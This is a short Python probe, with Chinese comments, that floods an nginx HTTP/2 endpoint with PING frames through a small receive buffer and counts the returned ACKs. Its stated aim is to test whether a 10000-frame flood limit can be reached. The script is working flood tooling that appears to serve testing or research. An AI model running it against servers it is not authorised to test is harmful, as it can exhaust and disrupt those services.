#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""probe_flush.py — 探针：PING 洪水下 nginx 的冲刷/堆积行为（判定 10000 帧上限可达性）"""
import socket
import sys
import time

PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"


def frame(kind, flags, stream, data=b""):
    return len(data).to_bytes(3, "big") + bytes((kind, flags)) + stream.to_bytes(4, "big") + data


def main():
    host, port, n = sys.argv[1], int(sys.argv[2]), int(sys.argv[3])
    rcvbuf = int(sys.argv[4]) if len(sys.argv) > 4 else 4096
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, rcvbuf)
    s.settimeout(5)
    s.connect((host, port))
    s.sendall(PREFACE + frame(4, 0, 0))
    hdr = s.recv(9)
    ln = int.from_bytes(hdr[:3], "big")
    if ln:
        s.recv(ln)
    s.sendall(frame(4, 1, 0))
    # 读一波初始帧（SETTINGS/WU）
    s.settimeout(0.5)
    try:
        init = s.recv(65536)
        print(f"init extra bytes={len(init)}")
    except socket.timeout:
        pass

    t0 = time.monotonic()
    ping = frame(6, 0, 0, b"PROBE-88")
    sent = 0
    try:
        while sent < n:
            s.sendall(ping * 1000)
            sent += 1000
    except (BlockingIOError, BrokenPipeError, ConnectionResetError) as e:
        print(f"send blocked at {sent}: {type(e).__name__}")
    t_send = time.monotonic() - t0
    print(f"sent {sent} pings in {t_send:.2f}s")

    # 读 6s 统计 PING ACK
    s.settimeout(0.5)
    buf = b""
    acks = 0
    bytes_in = 0
    t0 = time.monotonic()
    while time.monotonic() - t0 < 6:
        try:
            d = s.recv(262144)
            if not d:
                print("closed by server")
                break
            buf += d
            bytes_in += len(d)
        except socket.timeout:
            pass
        while len(buf) >= 9:
            ln2 = int.from_bytes(buf[:3], "big")
            if len(buf) < 9 + ln2:
                break
            if buf[3] == 6 and (buf[4] & 1):
                acks += 1
            buf = buf[9 + ln2:]
    print(f"received {bytes_in} bytes, ping_acks={acks}")
    s.close()


if __name__ == "__main__":
    main()
